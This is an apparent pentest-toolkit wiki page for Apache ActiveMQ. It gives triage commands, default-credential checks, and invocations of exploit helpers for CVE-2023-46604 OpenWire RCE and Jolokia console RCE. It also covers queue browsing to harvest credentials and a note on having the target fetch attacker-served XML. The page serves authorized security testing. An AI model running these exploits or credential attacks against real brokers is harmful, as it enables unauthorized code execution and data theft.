---
service: activemq
title: Apache ActiveMQ
ports: 61616, 8161, 5672, 61613
aliases: openwire, stomp, amqp
---

# ActiveMQ — quick wins

**When you see it:** 8161/tcp exposes a management surface — distinguish three states
before you talk about RCE: `NO-AUTH` (console open to the world), `admin:admin WORKS` (default
credentials confirmed by the unauthenticated→authenticated `/admin/` status transition), and
rejected credentials (needs a cred spray). Only after that, verify that the required Jolokia
MBean operation is actually exposed by inspecting `/api/jolokia/list` — a successful
`/admin/` login proves credentials, not code execution. 61616/tcp (OpenWire) remains a
pre-auth RCE candidate for CVE-2023-46604 on unpatched ActiveMQ 5.x brokers.

> Authorized testing only. Triage is read-only; steps marked ✏️ write to / execute on the
> target — get sign-off, and use the repo helpers which stage cleanup.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-activemq.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-activemq.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `61616, 8161, 5672, 61613`.
- Environment gates grepped from the dispatcher source:
  - `ENUM_PARALLEL`

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `curl`

### Phase catalog

- **1 / discovery** — AMQP/REST endpoint discovery
- **2 / enumeration** — Queue and user-surface checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- v17 real-daemon sweep (v0.36.17): REAL-DAEMON-CLEAN.
- v5 real-network sweep (v0.36.23): **LIVE-REAL-CLEAN** against `127.0.0.1:61616` (rc=0) — real broker; OpenWire + Jolokia/console on 8161

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
nmap -sV -p 61616,8161,5672,61613 H            # confirm OpenWire/console/AMQP/STOMP presence
curl -sI http://H:8161/admin/                  # unauth /admin/ response (expect 401 if gated)
curl -sI -u admin:admin http://H:8161/admin/   # auth transition: 401→2xx/3xx = valid creds
curl -s -u admin:admin http://H:8161/api/jolokia/list | head -c 4000  # MBean operation surface
```

> `BrokerVersion` may return 403 on Jolokia ≥ 1.5 even with valid console credentials; do
> not read that 403 as "creds rejected". The dispatcher classifies credentials from the
> unauthenticated-vs-authenticated `/admin/` status change — mirror that logic manually.

## Quick wins

### OpenWire pre-auth RCE — CVE-2023-46604 ✏️
```sh
python3 standalones/activemq/activemq-cve-2023-46604.py --target H --exploit -- id
```
*Why:* OpenWire's marshaller instantiates an attacker-named class via a Spring
`ClassPathXmlApplicationContext` URL → unauthenticated RCE on ActiveMQ < 5.15.16 / 5.16.7 /
5.17.6 / 5.18.3. The most reliable first shot; repo helper serves the XML and payload.

### Jolokia / web-console RCE ✏️
```sh
standalones/activemq/activemq-jolokia-rce.sh --target H --user admin --pass admin --exploit -- id
```
*Why:* `admin:admin` on the console exposes Jolokia; an MBean call (`createConfiguration` /
Camel or the classic `exec`-via-MBean chain) yields command execution without touching
OpenWire.

### Read/enumerate queues (console API)
```sh
standalones/activemq/activemq-queues.sh --target H --user admin --pass admin
```
*Why:* queues carry inter-service payloads and credentials; the console REST/Jolokia API
lists queues + message counts and can browse messages with authenticated read only.

### STOMP / AMQP anonymous check
```sh
printf 'CONNECT\naccept-version:1.2\n\n\x00\n' | nc H 61613     # STOMP banner/CONNECTED?
nmap -sV --script amqp-info -p 5672 H
```
*Why:* STOMP (61613) and AMQP (5672) often allow anonymous connect on the same broker — a
second read/write path into the same queues.

## aranum helpers
- `aranumtoolkit/network/enum-activemq.sh` — checks the HTTP auth gate and Jolokia surface
  on 8161, heuristically confirms OpenWire on 61616, and saves unclassified raw responses
  for 5672/61613; only the Jolokia response may disclose a version. AMQP/STOMP receive only
  a generic `QUIT` banner grab — no protocol validation or version extraction. Only the
  four literal ports are handled; a non-standard ActiveMQ port is skipped. External tools
  required: `curl`, `nc`, `timeout`, and `xxd` (OpenWire).
- `standalones/activemq/activemq-cve-2023-46604.py` — OpenWire RCE (`--exploit`).
- `standalones/activemq/activemq-jolokia-rce.sh` — Jolokia/console RCE (`--exploit`).
- `standalones/activemq/activemq-quickwin.sh`, `activemq-queues.sh` — fast checks / queue browse.

## Gotchas
- Console realm may use non-default creds — `admin:admin` / `admin:activemq` first, then move on.
- OpenWire RCE needs the broker to fetch your XML — outbound HTTP from the target must reach `ATT`.
- ActiveMQ **Artemis** (the newer broker) does NOT share CVE-2023-46604 (classic ActiveMQ 5.x only) — check `BrokerVersion` first.
- 5.18.3+/5.17.6+/5.16.7+/5.15.16+ are patched; confirm the exact version before firing.

## Sources
- CVE-2023-46604 advisories; Jolokia MBean RCE writeups; HackTricks `61616-pentesting-activemq`;
  `standalones/activemq/README.md`.

<!-- rev10:capabilities:start -->
<!-- synced from enum-activemq.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--targets`
- `--timeout`

### External tools used

`curl`, `nc`

### CVEs / KB references

- [CVE-2023-46604](https://nvd.nist.gov/vuln/detail/CVE-2023-46604)

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.27)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-activemq.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `apache/activemq-classic:5.18.3`

**Wire-protocol surface:** apache/activemq-classic serves STOMP, OpenWire, and the Jetty web console on standard ports.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `0.13s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

